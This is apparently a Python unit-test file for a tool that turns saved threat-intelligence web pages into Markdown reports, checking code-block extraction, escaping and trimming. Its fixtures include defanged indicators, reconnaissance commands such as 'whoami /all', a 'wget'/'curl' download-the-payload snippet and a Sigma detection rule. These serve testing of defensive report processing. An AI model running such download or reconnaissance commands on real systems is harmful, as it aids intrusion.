""" Indicators, file names and code are kept as they are in the Markdown of a report. Run with: python -m unittest discover tests """
import re
import unittest
from pathlib import Path

from test_dedup import ms
from test_page_clutter import BODY, TITLE, ClutterTestCase, page, paragraphs

INDICATORS = "Stage two is hxxps://cdn.cloudshare[.]sbs/cdn/adjust_static_windows.js in AIIMS_Raipur.zip, it drops C:\\Windows\\*.dll."
SECURELIST = Path("/home/koenv/Documents/zsazsa/input/demo/scraper-samples/pages/securelist-iis-crayon.html")
CRAYON = """<div class="urvanov-syntax-highlighter-syntax crayon-theme-classic">
<div class="crayon-toolbar"><span>Copy</span></div>
<div class="crayon-plain-wrap"><textarea class="urvanov-syntax-highlighter-plain print-no" readonly>Dim __parser
If x_y Then
  Run()</textarea></div>
<div class="crayon-main"><table class="crayon-table"><tr class="crayon-row">
<td class="crayon-nums"><div class="crayon-nums-content"><div class="crayon-num">1</div><div class="crayon-num">2</div><div class="crayon-num">3</div></div></td>
<td class="crayon-code"><div class="crayon-pre"><div class="crayon-line"><span>Dim</span> <span>__parser</span></div>
<div class="crayon-line">If x_y Then</div><div class="crayon-line">  Run()</div></div></td>
</tr></table></div></div>"""
PYGMENTS = """<table class="highlighttable"><tr><td class="linenos"><div class="linenodiv"><pre>1
2</pre></div></td><td class="code"><div class="highlight"><pre>reg query HKLM\\Run
del payload_x64.dll</pre></div></td></tr></table>"""
INDICATOR_TABLE = """<table><tr><th>Hash</th><th>Type</th><th>Description</th></tr>
<tr><td>9f86d081884c7d659a2feaa0c55ad015</td><td>MD5</td><td>locker_esxi</td></tr></table>"""


def code(report) -> list:
    return re.findall(r"```[^\n]*\n(.*?)```", report, re.S)


class TestEscapes(ClutterTestCase):
    def test_indicators_not_escaped(self):
        report = self.convert(page("<article><h1>{}</h1>{}<p>{}</p></article>".format(TITLE, paragraphs(), INDICATORS)))
        self.assertIn(INDICATORS, report)

    def test_whole_page_not_escaped(self):
        report = self.convert(page("<p>Short note on AIIMS_Raipur.zip and xp_cmdshell.</p>"))
        self.assertIn("AIIMS_Raipur.zip and xp_cmdshell", report)
        self.assertNotIn("\\_", report)


class TestCodeBlocks(ClutterTestCase):
    def convert_code(self, html) -> str:
        return self.convert(page("<article><h1>{}</h1>{}{}</article>".format(TITLE, paragraphs(), html)))

    def test_crayon(self):
        report = self.convert_code(CRAYON)
        self.assertEqual([block.strip() for block in code(report)], ["Dim __parser\nIf x_y Then\n  Run()"])
        self.assertEqual(report.count("Dim __parser"), 1)
        self.assertNotIn("Copy", report)

    def test_crayon_without_plain_copy(self):
        report = self.convert_code(re.sub(r"<textarea.*?</textarea>", "", CRAYON, flags=re.S))
        self.assertEqual([block.strip() for block in code(report)], ["Dim __parser\nIf x_y Then\n  Run()"])

    def test_pygments(self):
        report = self.convert_code(PYGMENTS)
        self.assertEqual([block.strip() for block in code(report)], ["reg query HKLM\\Run\ndel payload_x64.dll"])
        self.assertNotIn("| 1", report)

    def test_highlightjs_line_numbers(self):
        rows = "".join("<tr><td class='hljs-ln-line hljs-ln-numbers'>{}</td><td class='hljs-ln-line hljs-ln-code'>{}</td></tr>".format(n, line)
                       for n, line in enumerate(["whoami /all", "net user"], start=1))
        report = self.convert_code("<pre><code><table class='hljs-ln'>{}</table></code></pre>".format(rows))
        self.assertIn("whoami /all\nnet user", report)
        self.assertNotIn("| 1", report)

    def test_indicator_table_stays_a_table(self):
        report = self.convert_code(INDICATOR_TABLE)
        self.assertIn("| 9f86d081884c7d659a2feaa0c55ad015 | MD5 | locker_esxi |", report)
        self.assertEqual(code(report), [])


class TestTrimCode(unittest.TestCase):
    SIGMA = "```\ntitle: IIS worker spawns cmd\n\ndetection:\n  selection:\n    ParentImage|endswith: w3wp.exe\n\ntags:\n  - attack.t1190\n```"

    def test_code_block_with_tags(self):
        text = "# {}\n\n{}\n\n{}\n\nPatch now and rotate the machine keys.\n\nTags: iis".format(TITLE, "\n\n".join(BODY), self.SIGMA)
        report = ms.trim_report(text, TITLE, False)
        self.assertIn(self.SIGMA, report)
        self.assertIn("Patch now", report)
        self.assertNotIn("Tags: iis", report)

    def test_comment_in_code_is_not_the_title(self):
        """ No heading has the title, so the report would start at the first # heading """
        text = "{}\n\n```\nwget hxxp://x[.]y/p\n\n# Download the payload\ncurl -O p\n```\n\n{}".format(BODY[0], "\n\n".join(BODY[1:] * 2))
        self.assertTrue(ms.trim_report(text, "", True).startswith(BODY[0]))

    def test_blocks(self):
        self.assertEqual(ms.markdown_blocks("a\n\n```\nb\n\n\n  c\n```\n\nd"), ["a", "```\nb\n\n\n  c\n```", "d"])
        # Securelist code has U+2028 line separators; only \n ends a line
        self.assertEqual(ms.markdown_blocks("```\nIf P=0\u2028End Sub\n```"), ["```\nIf P=0\u2028End Sub\n```"])


@unittest.skipUnless(SECURELIST.exists(), "saved Securelist page not found")
class TestSecurelist(ClutterTestCase):
    def test_saved_page(self):
        report = self.convert(SECURELIST.read_text(), "https://securelist.com/tr/cve-2026-142748-nemesiis/122238/",
                              "Critical RCE vulnerability in Microsoft IIS ASP.NET (CVE-2026-142748)")
        self.assertNotIn("\\_", report)
        self.assertEqual(report.count("GET /(X(A))"), 1)
        self.assertTrue(any("Dim __parser" in block for block in code(report)))


if __name__ == "__main__":
    unittest.main()
